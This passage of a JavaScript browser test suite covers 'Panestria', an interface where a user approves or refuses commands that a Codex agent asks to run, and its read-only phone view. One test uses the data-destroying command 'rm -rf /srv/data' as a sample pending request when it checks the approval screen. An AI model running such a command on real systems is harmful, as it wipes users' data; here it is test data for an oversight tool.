    // The list has every question. Or it has not, and the owner has left the work, so nobody reads its history any more.
    for(const more_waiting of [false,true]) {
      const [one,asked] = waitsFor('One'), entry = Object.assign(did(1,'REQUEST'),{request_id:asked.id,request_state:'WAITING'}), s = {threads:[one],waiting:[asked],known:[asked],more_waiting,entries:{[one.id]:[entry]}}; const [closed,release] = gate();
      s.hook = async({path,refuse})=>{if(path.endsWith('/decision')) {s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0}); await closed; await refuse('request_not_waiting','Too late.'); return true;}};
      const {page,close,show,refuse,home,row} = await open(s); await show('One'); await expect(refuse).toBeVisible(); await sleep(1300); await refuse.click(); if(more_waiting) await home(); release();
      if(more_waiting) await expect(row('One')).toContainText('Your answer did not count',{timeout:9000}); else await expect(page.locator('.banner.bad')).toContainText('Your “no” to an earlier question did not count.',{timeout:9000}); await close();}
  },
  async 'work that is not in the list of questions still shows its own'() {
    const [one,asked] = waitsFor('One'), entry = Object.assign(did(1,'REQUEST'),{request_id:asked.id,request_state:'WAITING'}), {page,close,show,allow} = await open({threads:[one],known:[asked],more_waiting:true,entries:{[one.id]:[entry]}}); await show('One'); await expect(allow).toBeVisible(); for(let i=0;i<30;i++) {await sleep(100); assert.equal(await allow.count(),1);} await close();
  },
  async 'a message that was not sent does not hide the question'() {
    const [one,asked] = waitsFor('One'), s = {threads:[one],hook:async({path,refuse})=>{if(path.endsWith('/orders')) {await refuse('limit','The limit is reached.'); return true;}}}; one.state = 'WORKING'; one.waiting_requests = 0;
    const {page,close,show,row,field,home} = await open(s); await show('One'); await field.fill('More'); await field.press('Enter'); await expect(page.locator('.failed')).toBeVisible(); s.waiting = [asked]; Object.assign(one,{state:'NEEDS_YOU',waiting_requests:1});
    await home(); await expect(row('One')).toContainText('Your message was not sent. Codex wants to run a command. 30 min left'); await expect(row('One').locator('code')).toHaveText('make test'); await close();
  },
  async 'the answer that is shown belongs to the question that was answered'() {
    const [one,first] = waitsFor('One',{},{command:'ls'}), s = {threads:[one],waiting:[first]}, {page,close,show,allow} = await open(s); await show('One'); await ready(allow); await allow.click(); await expect(page.locator('.banner')).toContainText('Allowed.');
    s.waiting = [wish(one,{command:'rm -rf /srv/data'})]; Object.assign(one,{state:'NEEDS_YOU',waiting_requests:1}); await expect(page.locator('.part pre')).toHaveText('rm -rf /srv/data'); s.waiting = []; Object.assign(one,{state:'WORKING',waiting_requests:0}); await expect(allow).toHaveCount(0); await expect(page.getByText('Allowed.')).toHaveCount(0); await close();
  },
  async 'what came while nobody looked is new'() {
    // The page has asked for the history when the tab is hidden, and gets it after that.
    const [closed,release] = gate(); let hold = false, held = false; const one = working(), list = [said(1,'m1')], s = {threads:[one],entries:{[one.id]:list},hook:async({path})=>{if(hold && path.endsWith(one.id)) {held = true; await closed;}}}, {page,close,show} = await open(s);
    const hide = hidden => page.evaluate(hidden=>{Object.defineProperty(document,'hidden',{configurable:true,value:hidden}); document.dispatchEvent(new Event('visibilitychange'));},hidden);
    await show('One'); await expect(page.getByText('m1')).toBeVisible(); hold = true; await expect.poll(()=>held).toBe(true); await hide(true); list.push(said(2,'m2')); release(); await expect(page.getByText('m2')).toBeAttached(); await sleep(100); await hide(false); await expect(page.getByText('New since you last looked')).toBeVisible(); await close();
  },
  async 'work that stopped early stays for a day, and projects of the same name have their folder'() {
    const hours = count => new Date(Date.now()-count*36e5).toISOString(), s = {threads:[thread({title:'Lost now',state:'UNKNOWN',changed_at:hours(23),folder:'/home/me/a/app'}),thread({title:'Lost before',state:'UNKNOWN',changed_at:hours(25),folder:'/home/me/a/app'}),working({title:'Other',folder:'/home/me/b/app'})]}, {page,close,row} = await open(s);
    await expect(row('Lost now')).toBeVisible(); await expect(page.getByText('1 stopped early.')).toBeVisible(); await expect(row('Lost before')).toHaveCount(0); assert.deepEqual(await page.locator('.projects h2').allInnerTexts(),['app (/home/me/a/app)','app (/home/me/b/app)']); assert.deepEqual((await page.getByLabel('Project',{exact:true}).locator('option').allInnerTexts()).slice(0,2).sort(),['app (/home/me/a/app)','app (/home/me/b/app)']); await close();
  },
  async 'only the first questions are read ahead, and what is not shown any more is forgotten'() {
    const reads = [], work = Array.from({length:9},(_,i)=>waitsFor('W'+i)), s = {threads:work.map(([one])=>one),waiting:work.map(([,asked])=>asked),hook:async({path,post})=>{if(!post && path.includes('/requests/')) reads.push(path.split('/').pop());}}, {page,close} = await open(s); await expect(page.locator('.queue code')).toHaveCount(6); await sleep(400); assert.equal(new Set(reads).size,6); await close();
    const one = working(), known = Array.from({length:23},(_,i)=>wish(one,{command:'c'+i})), list = known.map((asked,i)=>Object.assign(did(i+1,'REQUEST'),{request_id:asked.id,request_state:'ALLOWED'})), t = {threads:[one],known,entries:{[one.id]:list},hook:async({path})=>{if(path.includes('/requests/')) reads.push(path.split('/').pop());}}, next = await open(t), entry = i => next.page.locator(`[data-seq="${i+1}"]`); await next.show('One');
    // All that are open stay open, however many they are.
    for(let i=0;i<23;i++) await entry(i).getByRole('button',{name:'Show it'}).click(); await sleep(2500); for(const i of [0,1,22]) await expect(entry(i).locator('pre')).toHaveText('c'+i);
    for(let i=0;i<23;i++) await entry(i).getByRole('button',{name:'Hide it'}).click(); await sleep(2500); reads.length = 0; await entry(0).getByRole('button',{name:'Show it'}).click(); await expect(entry(0).locator('pre')).toHaveText('c0'); assert.deepEqual(reads,[known[0].id]); await next.close();
  },
  // ---- What the page says ----
  async 'without an answer from Panestria, the page does not say that nothing is new'() {
    let down = false; const one = working({changed_at:new Date(Date.now()-4.8*6e4).toISOString()}), s = {threads:[one],hook:async({route,path})=>{if(down && path.startsWith('/v1/')) {await route.abort(); return true;}}}, {page,close,row} = await open(s); await expect(row('One')).toContainText('Codex is working'); down = true; await expect(page.getByText('Panestria does not answer.')).toBeVisible();
    await page.evaluate(()=>{const now = Date.now.bind(Date); Date.now = () => now()+36e5;}); await sleep(16000); await expect(row('One')).not.toContainText('nothing new'); await close();
  },
  async 'the page says what is not known'() {
    let down = false; const lost = thread({title:'Lost',state:'UNKNOWN',waiting_requests:1}), old = thread({title:'Old',state:'CLOSED',can_start:true,folder:null}), s = {threads:[lost,old],running:1,may_run:2,more_waiting:true,waiting:[wish(lost)],hook:async({route,path})=>{if(down && path.startsWith('/v1/')) {await route.abort(); return true;}}};
    s.entries = {[lost.id]:[told(1,'First','UNKNOWN'),told(2,'Second','REFUSED','stopped'),told(3,'Third','DONE')]}; const {page,close,show,row,field,home} = await open(s);
    await expect(row('Lost')).toContainText('Codex wants to run a command'); await expect(page.getByText('Only the oldest 1 questions are shown.')).toBeVisible(); s.waiting = []; s.more_waiting = false; lost.waiting_requests = 0; await expect(row('Lost')).toContainText('Contact with Codex was lost');
    await show('Lost'); await expect(page.getByText('nobody knows what it finished. Its last program may still run.')).toBeVisible();
    await expect(page.locator('[data-seq="1"]')).toContainText('Nobody knows whether this arrived.'); await expect(page.locator('[data-seq="2"]')).toContainText('Not delivered: your stop came first.'); await expect(page.locator('[data-seq="3"] small')).toHaveCount(0);
    await show('Old'); await expect(page.getByText('so it cannot go on')).toBeVisible(); await expect(field).toBeDisabled();
    await home(); await page.getByRole('button',{name:'Settings'}).click(); await expect(page.getByText('1 open now, and 6 are possible at once. 2 more ended, but it is not confirmed')).toBeVisible();
    down = true; await expect(page.getByText('Panestria does not answer. What you see may be old. Trying again…')).toBeVisible(); await close();
  },
  async 'the history has no silent gap and no old state'() {
    const one = thread({state:'WORKING'}), asked = wish(one), list = Array.from({length:120},(_,i)=>said(i+1,'m'+(i+1))), [closed,release] = gate(); list[75] = did(76,'REQUEST'); Object.assign(list[75],{request_id:asked.id,request_state:'REFUSED'});
    const s = {threads:[one],known:[asked],entries:{[one.id]:list},hook:async({url})=>{if(url.searchParams.get('before')==='71') await closed;}}, {page,close,show} = await open(s), entry = seq => page.locator(`[data-seq="${seq}"]`), older = page.getByRole('button',{name:'Show what was before'}); await show('One');
    await expect(entry(76)).toContainText('You did not allow it.'); await entry(76).getByRole('button',{name:'Show it'}).click(); await expect(entry(76).locator('pre')).toHaveText('make test');
    list[80] = told(81,'late','TAKEN'); await expect(entry(81)).toContainText('Being delivered'); list[80] = told(81,'late','DONE'); for(let i=121;i<=140;i++) list.push(said(i,'m'+i)); await expect(entry(140)).toBeVisible(); await expect(entry(81)).not.toContainText('Being delivered');
    await older.click(); for(let i=141;i<=260;i++) list.push(said(i,'m'+i)); await expect(entry(260)).toBeVisible(); release(); await expect(older).toBeEnabled();
    const shown = () => page.locator('[data-seq]').evaluateAll(found=>found.map(element=>Number(element.dataset.seq))), from = first => Array.from({length:261-first},(_,i)=>first+i);
    assert.deepEqual(await shown(),from(211)); await older.click(); await expect(entry(161)).toBeAttached(); assert.deepEqual(await shown(),from(161)); await close();
  },
  async 'the newest is in view, unless the owner reads what is older'() {
    const one = thread({state:'WORKING'}), list = Array.from({length:60},(_,i)=>said(i+1,'m'+(i+1))), s = {threads:[one],entries:{[one.id]:list}}, {page,close,show} = await open(s), entry = seq => page.locator(`[data-seq="${seq}"]`); await show('One');
    await expect(entry(60)).toBeInViewport(); list.push(said(61,'m61')); await expect(entry(61)).toBeInViewport(); await page.locator('.page').hover(); await page.mouse.wheel(0,-900); await sleep(150);
    const at = () => entry(50).evaluate(element=>Math.round(element.getBoundingClientRect().top)), before = await at(); list.push(said(62,'m62')); await expect(entry(62)).toBeAttached(); assert.equal(await at(),before);
    await page.locator('.page').evaluate(element=>{element.scrollTop = 0;}); await sleep(100); const first = await entry(13).evaluate(element=>Math.round(element.getBoundingClientRect().top)); await page.getByRole('button',{name:'Show what was before'}).click(); await expect(entry(1)).toBeAttached();
    assert.ok(Math.abs(await entry(13).evaluate(element=>Math.round(element.getBoundingClientRect().top))-first)<60); await close();
  },
  async 'commands and files are folded, and say what failed'() {
    const one = thread(), s = {threads:[one],entries:{[one.id]:[told(1,'Go','DONE'),did(2,'COMMAND',{text:'make',exit_code:0}),did(3,'COMMAND',{text:'make test',exit_code:2}),did(4,'FILES',{text:'declined',files:['a.py']}),said(5,'Done.'),did(6,'TURN_ENDED',{result:'LIMIT_REACHED'})]}}, {page,close,show} = await open(s); await show('One');
    await expect(page.getByText('make test')).toBeHidden(); await page.getByText('Codex ran 2 commands (1 failed) and did not get to change 1 file').click(); await expect(page.getByText('It failed with the error number 2.')).toBeVisible(); await expect(page.getByText('Not changed, because it was not allowed')).toBeVisible(); await expect(page.getByText('The limit of your plan is reached.')).toBeVisible(); await close();
  },
  // ---- 11: everything else is as before ----
  async 'other parts keep their page'() {
    for(const [scopes,hash] of [['activity ask',''],['agents activity ask','#more']]) {
      const s = {session:false,hash}, {page,close} = await open(s,{pair:false,scopes}); await expect(page.locator('html.home')).toHaveCount(0); await expect(page.getByRole('region',{name:'Ask session',exact:true})).toBeVisible(); await expect(page.getByRole('region',{name:'Agents session',exact:true})).toHaveCount(0);
      assert.equal(await page.evaluate(()=>getComputedStyle(document.body).overflow),'visible'); await close();
    }
    const s = {scopes:['agents']}, {page,close} = await open(s,{pair:false}); await expect(page.getByRole('heading',{name:'Load this page again'})).toBeVisible(); await close();
  },
  async 'without an AI the page says so'() {
    const s = {agents:[{agent:'codex',reason:'agent_unavailable'}]}, {page,close,fresh} = await open(s); await expect(page.getByRole('heading',{name:'No AI is ready yet'})).toBeVisible(); await expect(page.getByText('Cannot be used now. To look for the reason: panestria doctor')).toBeVisible(); await expect(fresh).toHaveCount(0);
    await close();
    const ways = [['agent_program_missing','Set it up first: panestria agents add codex'],['agent_sign_in_missing','Sign in first: panestria agents sign-in codex'],['agent_sign_in_damaged','Sign in again: panestria agents sign-in codex'],
      ['agent_docker_unavailable','Docker does not answer. Start it, then wait a moment. To look for the reason: panestria doctor'],['agent_docker_too_old','This Docker is too old to keep an agent away from your computer. Update it to version 28 or newer'],['agent_folder_refused',/^No agent may work in the folder where Panestria keeps its data\. /],['agent_image_missing','Get its container first: panestria sandbox prepare-image'],['agent_not_supported','Comes later'],['agent_new','Cannot be used now (agent_new)']];
    await Promise.all(ways.map(async([reason,says])=>{const {page,close} = await open({agents:[{agent:'codex',reason}]}); await expect(page.getByText(says,{exact:true})).toBeVisible(); await close();}));
    // With earlier work, too: there is no field for new work then, and the page says why. A phone only shows the work.
    const one = thread({title:'Earlier'}), off = {threads:[one],agents:[{agent:'codex',reason:'agent_docker_unavailable'}],entries:{[one.id]:[told(1,'Go','DONE'),did(2,'STOPPED',{text:'agent_sign_in_missing'}),did(3,'STOPPED',{text:'killed'})]}};
    const at = await open(off), region = at.page.getByRole('region',{name:'No AI is ready'}); await expect(region).toContainText('No AI can be used now'); await expect(region).toContainText('Docker does not answer.'); await expect(at.fresh).toHaveCount(0);
    await at.show('Earlier'); await expect(at.page.getByText('Codex could not start. Sign in first: panestria agents sign-in codex')).toBeVisible(); await expect(at.page.getByText('The program of Codex ended (killed).')).toBeVisible(); await at.close();
    const all = await open({threads:[one],agents:two}); await expect(all.fresh).toBeVisible(); await expect(all.page.getByRole('region',{name:'No AI is ready'})).toHaveCount(0); await all.close();
    const small = await open(off,onPhone); await expect(small.page.getByText('Earlier')).toBeVisible(); await expect(small.page.getByText('No AI can be used now')).toHaveCount(0); await small.close();
  },
  async 'a wrong code says so, and a right one opens the page by itself'() {
    const s = {session:false}, {page,close,enter,fresh} = await open(s,{pair:false}); await expect(page.getByText('panestria pair-code --scope agents')).toBeVisible(); await enter('00000000'); await expect(page.getByRole('alert')).toContainText('That code did not work.'); await expect(page.getByLabel('Enter the code that it prints:')).toBeFocused(); await expect(page.getByLabel('Enter the code that it prints:')).toHaveValue(''); await page.keyboard.type('abcd-ef12'); await expect(fresh).toBeFocused(); await close();
  },
  // ---- The owner's phone: the same work, and nothing to press ----
  async 'on a phone all of it can be seen and nothing changed'() {
    const [one,asked] = waitsFor('Add payment reminders',{},{command:'npm run migrate',reason:'For the test copy.'}), work = working({title:'Faster list'}), done = thread({title:'Tax'}), closed = thread({title:'Old',state:'CLOSED',can_start:true});
    const s = {threads:[one,work,done,closed],waiting:[asked],entries:{[work.id]:[told(1,'Make it fast.','DONE'),said(2,'I look for the cause.')],[done.id]:[told(1,'Repair it.','REFUSED','stopped'),said(2,'Done.')]}};
    s.session = false; const {page,close,show,enter,row} = await open(s,onPhone); await enter(); await expect(page.getByRole('heading',{name:'1 thing needs you'})).toBeVisible();  // With its code, the page could send something.
    await expect(row('Add payment reminders')).toContainText('Codex wants to run a command'); await expect(row('Add payment reminders').locator('code')).toHaveText('npm run migrate');
    const pressed = [], look = async () => {  // Every button and field of a page. The phone has none that changes something.
      const shown = await page.evaluate(()=>[...document.querySelectorAll('button,input,textarea,select,[contenteditable]')].filter(one=>one.checkVisibility()).map(one=>one.matches('.row') ? 'row' : one.innerText || one.tagName));
      pressed.push(...shown); await expect(page.getByText('This phone only shows the work.')).toBeVisible();
      assert(await page.evaluate(()=>document.documentElement.scrollWidth<=innerWidth));
    };
    await look(); await show('Add payment reminders'); await expect(page.getByRole('heading',{name:'May Codex run this command?'})).toBeVisible();
    await expect(page.locator('.part pre')).toHaveText('npm run migrate'); await expect(page.getByText('For the test copy.')).toBeVisible(); await expect(page.getByText(/You have \d+ min to answer/)).toBeVisible(); await look();
    await page.keyboard.press('Control+Enter'); await sleep(1300); await page.keyboard.press('Control+Enter');
    await phoneHome(page); await row('Faster list').click(); await expect(page.getByText('I look for the cause.')).toBeVisible(); await page.getByText('About this work').click(); await look();
    await phoneHome(page); await row('Tax').click(); await expect(page.getByText('Done.',{exact:true})).toBeVisible(); await look();
    await phoneHome(page); await button(page,'Show earlier work (1)').click(); await row('Old').click(); await expect(page.getByText('It is closed.',{exact:true})).toBeVisible(); await look();
    assert.deepEqual([...new Set(pressed)].sort(),['Hide earlier work','Settings','Show earlier work (1)','row','‹ All work'].filter(name=>pressed.includes(name)).sort()); assert.deepEqual(s.sent,['/v1/session/pair']); await close();
  },
  async 'a phone opens with its long code, and can log out'() {
    const s = {session:false,threads:[thread({title:'One'})]}, {page,close,enter,row} = await open(s,onPhone); await expect(page.getByText('panestria phone pair-code --config phone.json')).toBeVisible();
    await enter('0'.repeat(32)); await expect(page.getByRole('alert')).toContainText('That code did not work.'); s.session = false;
    await enter('abcd ef12-3'); await expect(page.getByText('ABCD EF12 3 · 23 to go')).toBeVisible(); assert(await page.evaluate(()=>document.documentElement.scrollWidth<=innerWidth)); assert.equal(s.sent.length,1);
    await enter('a'.repeat(23)); await expect(row('One')).toBeVisible(); await button(page,'Settings').click(); await expect(page.getByText(/It can look until \d/)).toBeVisible(); await expect(page.getByText('AIs on this computer')).toHaveCount(0);
    await button(page,'Log out').click(); await expect(page.getByText('You are logged out.')).toBeVisible(); await expect(row('One')).toHaveCount(0); assert.deepEqual(s.sent,['/v1/session/pair','/v1/session/pair','/v1/session/logout']); await close();
  },
  async 'a pasted code with spaces opens a phone too'() {
    const s = {session:false,threads:[thread({title:'One'})]}, {page,close,row} = await open(s,onPhone); await page.getByLabel('Enter the code that it prints').fill('abcd ef12 '.repeat(4)); await expect(row('One')).toBeVisible(); await close();
  },
  async 'after a reload a phone still looks, and says how to end that'() {
    const s = {threads:[thread({title:'One'})]}, {page,close,row} = await open(s,onPhone); await expect(row('One')).toBeVisible(); await button(page,'Settings').click();
    await expect(page.getByText('panestria phone revoke --confirm-revocation --config phone.json SESSION_ID')).toBeVisible(); await expect(button(page,'Log out')).toHaveCount(0); await expect(page.getByRole('link',{name:'Open in a new tab'})).toHaveAttribute('href','/#more'); await close();
  },
  async 'a phone that is put away shows nothing, and comes back to the same place'() {
    const work = working({title:'Private name'}), s = {threads:[work],entries:{[work.id]:[said(1,'Private words')]}}, {page,close,show} = await open(s,onPhone); await show('Private name'); await expect(page.getByText('Private words')).toBeVisible();
    assert(!/Private/.test(await put(page,true))); await sleep(2500); assert(!/Private/.test(await page.content()));
    s.entries[work.id].push(said(2,'Something new')); await put(page,false); await expect(page.getByText('Something new')).toBeVisible(); await expect(page.locator('.page h1')).toHaveText('Private name');
    assert.match(await put(page,false,false),/no connection/); assert(!/Private/.test(await page.content())); await put(page,true,false); await put(page,false,false); await expect(page.getByText('no connection')).toBeVisible();
    await put(page,false); await expect(page.getByText('Private words')).toBeVisible();
    await page.evaluate(()=>{Object.defineProperty(document,'hidden',{configurable:true,value:true}); document.dispatchEvent(new Event('visibilitychange'));}); await expect(page.getByText('One moment…')).toBeVisible();
    await page.evaluate(()=>{Object.defineProperty(document,'hidden',{configurable:true,value:false}); window.dispatchEvent(new PageTransitionEvent('pageshow',{persisted:false}));}); await expect(page.getByText('Private words')).toBeVisible();  // Some browsers say only this.
    // Whatever was read before is over: the computer is asked once at a time.
    let reads = 0; s.hook = ({path}) => {if(path==='/v1/agents') reads++;}; await sleep(6500); assert(reads>=2 && reads<=5,String(reads)); await close();
  },
  async 'a phone that comes back can still log out, and has its settings open'() {
    const s = {session:false,threads:[working({title:'Private name'})]}, {page,close,enter} = await open(s,onPhone); await enter(); await button(page,'Settings').click(); await expect(button(page,'Log out')).toBeVisible();
    await put(page,true); await put(page,false); await expect(button(page,'Log out')).toBeVisible(); s.hook = ({path,route}) => path.endsWith('/logout') && (route.abort(),true); await button(page,'Log out').click();
    // Nobody knows whether that arrived. The page does not go back to the work by itself.
    await expect(page.getByText('did not confirm the logout')).toBeVisible(); await put(page,true); await put(page,false); await put(page,false,false); await put(page,false); await sleep(1500); assert(!/Private/.test(await page.content())); await expect(button(page,'Log out again')).toBeVisible(); await close();
  },
  async 'a session of a phone that ends in the settings does not begin there again'() {
    for(const refused of [false,true]) {  // By its time, or by the word of the server.
      const s = {session:false,lasts:refused ? 36e5 : 3000,threads:[working({title:'One'})]}, {page,close,enter,row} = await open(s,onPhone); await enter(); await button(page,'Settings').click(); await expect(button(page,'Log out')).toBeVisible(); if(refused) s.session = false;
      await expect(page.getByText('Your session has ended.')).toBeVisible({timeout:9000}); s.lasts = 36e5; await enter(); await expect(row('One')).toBeVisible(); await expect(button(page,'Log out')).toHaveCount(0); await close();
    }
  },
  async 'a page that a phone opens without a connection shows nothing'() {
    const s = {threads:[working({title:'Private name'})]}, {page,close,row} = await open(s,onPhone); await page.addInitScript(()=>Object.defineProperty(navigator,'onLine',{configurable:true,value:false}));
    await page.reload(); await expect(page.getByText('no connection')).toBeVisible(); await sleep(1500); assert(!/Private/.test(await page.content())); await put(page,false); await expect(row('Private name')).toBeVisible(); await close();
  },
  async 'the way back stays in view on a phone, and its own "back" does not leave Panestria'() {
    const long = working({title:'Long talk'}), s = {session:false,threads:[long],entries:{[long.id]:Array.from({length:45},(_,i)=>said(i+1,`Message ${i+1}. `.repeat(20)))}}, {page,close,enter,row} = await open(s,onPhone); await enter(); const list = page.getByRole('heading',{name:'Nothing needs you'});
    await row('Long talk').click(); await expect(page.getByText('Message 45.').first()).toBeInViewport(); await expect(page.locator('button.back')).toBeInViewport({ratio:1}); await expect(page.locator('.page h1')).toBeInViewport({ratio:1});
    const above = await page.evaluate(()=>[document.querySelector('.back').getBoundingClientRect().bottom,document.querySelector('.talk>header').getBoundingClientRect().top]); assert(above[1]>=above[0]-1,String(above));
    await page.goBack(); await expect(list).toBeVisible(); assert.equal(page.url(),'http://127.0.0.1:47391/'); await page.goForward(); await expect(page.locator('.page h1')).toHaveText('Long talk'); assert.deepEqual(await page.evaluate(()=>history.state),{opened:true});
    await phoneHome(page); await expect(list).toBeVisible(); assert.equal(await page.evaluate(()=>history.state),null);  // As the phone's own "back".
    await button(page,'Settings').click(); await expect(button(page,'Log out')).toBeVisible(); await page.goBack(); await expect(list).toBeVisible();
    await row('Long talk').click(); await page.reload(); await expect(list).toBeVisible(); await row('Long talk').click(); await expect(page.locator('.page h1')).toHaveText('Long talk'); await phoneHome(page); await expect(list).toBeVisible(); await close();
  },
  async 'a phone offers nothing in rare states either'() {
    const late = thread({title:'Late',state:'NEEDS_YOU',waiting_requests:1}), asked = wish(late,{command:'ls'},-1000), fresh = thread({title:'New',state:'CLOSED',started:false,can_start:true,events:0}), s = {threads:[late,fresh],waiting:[asked],more_waiting:true}, {page,close,row} = await open(s,onPhone);
    await expect(page.getByText('Answer some of them on your computer to see the others.')).toBeVisible(); await row('Late').click(); await expect(page.getByText('Its time is over. That counted as a no.')).toBeVisible(); await expect(page.locator('.part pre')).toHaveText('ls');
    assert.deepEqual(await page.getByRole('button').allInnerTexts(),['‹ All work']); await phoneHome(page); await button(page,'Show earlier work (1)').click(); await row('New').click(); await expect(page.getByText('It has not started yet.',{exact:true})).toBeVisible(); await expect(page.getByText(/Write to/)).toHaveCount(0); await close();
  },
  async 'a phone keeps a code that nobody refused, and finds it in what the terminal printed'() {
    const good = 'ABCDEF12'.repeat(4), s = {session:false,threads:[thread({title:'One'})]}, {page,close,enter,row} = await open(s,onPhone), field = page.getByLabel('Enter the code that it prints'), alert = page.getByRole('alert');
    s.hook = ({path,route}) => path.endsWith('/pair') && (route.abort(),true); await enter(); await expect(alert).toContainText('Your computer did not confirm the code. It is still here'); await expect(field).toHaveValue(good);
    s.hook = ({path,reply}) => path.endsWith('/pair') && (reply({code:'rate_limited'},429,{'retry-after':'40'}),true); await button(page,'Try again').click(); await expect(alert).toContainText('Try again in 40 seconds.'); await expect(field).toHaveValue(good);
    s.hook = ({path,refuse}) => path.endsWith('/pair') && (refuse('phone_transport_denied','no',403),true); await button(page,'Try again').click(); await expect(alert).toContainText('did not confirm the code. It is still here'); await expect(field).toHaveValue(good);
    // One wrong letter. It can be corrected, and whoever types a new code replaces the old one.
    s.hook = ({path,body,refuse}) => path.endsWith('/pair') && body.code!==good && (refuse('invalid_pairing_code','invalid_pairing_code',401),true); await field.fill('ABCDEF12'.repeat(3)+'ABCDEF13'); await expect(alert).toContainText('Compare it, or get a new one.'); await expect(field).toBeFocused(); await expect(field).toHaveValue('ABCDEF12'.repeat(3)+'ABCDEF13'); await expect(button(page,'Try again')).toHaveCount(0);
    await page.keyboard.type('0'); await expect(field).toHaveValue('0'); await page.keyboard.type('bcde12'); await page.evaluate(()=>document.activeElement.setSelectionRange(1,1)); await page.keyboard.type('a9'); await expect(field).toHaveValue('0A9BCDE12');
    await field.fill(`{"code": "${good.toLowerCase()}", "expires_in_seconds": 120, "origin": "https://192.168.1.20:8443"}`); await expect(row('One')).toBeVisible(); await close();
  },
  async 'a code for a phone that is too long is cut'() {
    const s = {session:false,threads:[thread({title:'One'})]}, {page,close,row} = await open(s,onPhone); await page.getByLabel('Enter the code that it prints').fill('ABCDEF12'.repeat(4)+'77'); await expect(row('One')).toBeVisible(); await close();
  },
  async 'a phone whose clock is wrong goes by the time of its computer'() {
    for(const minutes of [61,-61]) {
      const one = thread({title:'One',state:'NEEDS_YOU',waiting_requests:1}), asked = wish(one,{command:'ls'},3*60000), s = {session:false,lasts:36e5,threads:[one],waiting:[asked]}, {page,close,enter,row} = await open(s,onPhone); await page.addInitScript(by=>{const real = Date.now; window.shift = by; Date.now = () => real()+window.shift;},minutes*60000); await page.reload();
      let first = true; s.hook = async({path})=>{if(first && path==='/v1/agents') {first = false; await sleep(1500);}};  // Until the first overview, the phone does not know the time.
      await enter(); await expect(row('One')).toContainText('3 min left'); await sleep(2500);
      for(const by of [30,-90]) {await page.evaluate(by=>{window.shift += by*60000;},by); await sleep(2500); await expect(row('One')).toContainText('3 min left');}  // It is set while the computer answers.
      await row('One').click(); await expect(page.getByText('You have 3 min to answer.')).toBeVisible(); await close();}
  },
  async 'a phone does not say that a busy computer is silent'() {
    const s = {threads:[working({title:'Private name'})]}, {page,close,row} = await open(s,onPhone); await expect(row('Private name')).toBeVisible();
    s.hook = ({path,reply}) => path==='/v1/agents' && (reply({code:'rate_limited'},429,{'retry-after':'60'}),true); await expect(page.getByRole('heading',{name:'Your computer is busy'})).toBeVisible({timeout:30000}); assert(!/Private/.test(await page.content())); await close();
  },
  async 'a phone does not show what its computer no longer confirms'() {
    // Its clock is right, is wrong from the beginning, or is set while the computer is silent.
    await Promise.all([[0,0],[61,0],[-61,0],[0,-10]].map(async([wrong,later])=>{
      const s = {threads:[working({title:'Private name'})]}, {page,close,row} = await open(s,onPhone); await page.addInitScript(by=>{const real = Date.now; window.shift = by; Date.now = () => real()+window.shift*60000;},wrong); await page.reload(); await expect(row('Private name')).toBeVisible();
      s.hook = ({path,route}) => path==='/v1/agents' && (route.abort(),true); await expect(page.getByText('What you see may be old.')).toBeVisible({timeout:10000}); await page.evaluate(by=>{window.shift += by;},later);
      await expect(page.getByRole('heading',{name:'Your computer does not answer'})).toBeVisible({timeout:24000}); assert(!/Private/.test(await page.content()));
      s.hook = undefined; await expect(row('Private name')).toBeVisible({timeout:20000}); await close();
    }));
  },
  async 'the session of a phone ends in time, also when its clock is set back or the phone has slept'() {
    // While it sleeps, only the clock goes on, and what the page counts does not.
    for(const [lasts,by] of [[8000,-600000],[300000,600000]]) {
      const s = {session:false,lasts,threads:[working({title:'Private name'})]}, {page,close,enter,row} = await open(s,onPhone); await page.addInitScript(()=>{const real = Date.now; window.shift = 0; Date.now = () => real()+window.shift;}); await page.reload(); await enter(); await expect(row('Private name')).toBeVisible();
      s.hook = ({path,route}) => path==='/v1/agents' && (route.abort(),true); await expect(page.getByText('What you see may be old.')).toBeVisible({timeout:7000}); await page.evaluate(by=>{window.shift = by;},by); await expect(page.getByText('Your session has ended.')).toBeVisible({timeout:12000}); assert(!/Private/.test(await page.content())); await close();
    }
  },
  async 'two steps back at once do not leave Panestria'() {
    const s = {session:false,threads:[working({title:'One'})]}, {page,close,enter,row} = await open(s,onPhone); await enter(); const list = page.getByRole('heading',{name:'Nothing needs you'});
    for(let round = 0; round<2; round++) {
      await row('One').click(); await expect(page.locator('.page h1')).toHaveText('One'); await page.evaluate(()=>{for(let i = 0; i<3; i++) window.dispatchEvent(new KeyboardEvent('keydown',{key:'Escape'}));});
      await expect(list).toBeVisible(); await sleep(300); await expect(list).toBeVisible(); assert.equal(page.url(),'http://127.0.0.1:47391/');}
    await close();
  },
  async 'the settings of a phone fit when its text is twice as large'() {
    const s = {session:false,threads:[working({title:'One'})]}, {page,close,enter} = await open(s,onPhone); await enter(); await button(page,'Settings').click(); await expect(button(page,'Log out')).toBeVisible();
    const out = () => page.evaluate(()=>[...document.querySelectorAll('.box')].flatMap(box=>[...box.querySelectorAll('button,a,span,code')].filter(part=>part.getBoundingClientRect().right>box.getBoundingClientRect().right+1).map(part=>part.textContent)));
    const beside = await page.evaluate(()=>{const {top,bottom} = document.querySelector('.box .btn').getBoundingClientRect(), text = document.querySelector('.box li>span').getBoundingClientRect(); return text.top<bottom && text.bottom>top;}); assert(beside);
    for(const width of [390,195]) {await page.setViewportSize({width,height:844}); assert.deepEqual(await out(),[],String(width));}
    assert((await page.evaluate(()=>Math.min(...[...document.querySelectorAll('.box li>span')].map(text=>text.getBoundingClientRect().width))))>100);  // The text is not squeezed beside its button.
    await page.reload(); await button(page,'Settings').click(); await expect(page.getByText('phone revoke')).toBeVisible(); assert.deepEqual(await out(),[]); await close();
  },
  async 'a phone whose access was ended shows nothing'() {
    const s = {threads:[working({title:'Private name'})]}, {page,close,row} = await open(s,onPhone); await expect(row('Private name')).toBeVisible(); s.session = false;
    await expect(page.getByRole('heading',{name:'Open Panestria'})).toBeVisible({timeout:15000}); assert(!/Private/.test(await page.content())); await close();
  },
  async 'a phone and its server have to agree'() {
    for(const said of [{},{private_phone_enabled:true},{agents_watched:true},{private_phone_enabled:true,agents_watched:true,session_scopes:['agents']}]) {
      const s = {phone:said}, {page,close} = await open(s,onPhone); await expect(page.getByRole('heading',{name:'Load this page again'})).toBeVisible(); await close();}
  },
  async 'a phone without work says where it begins'() {
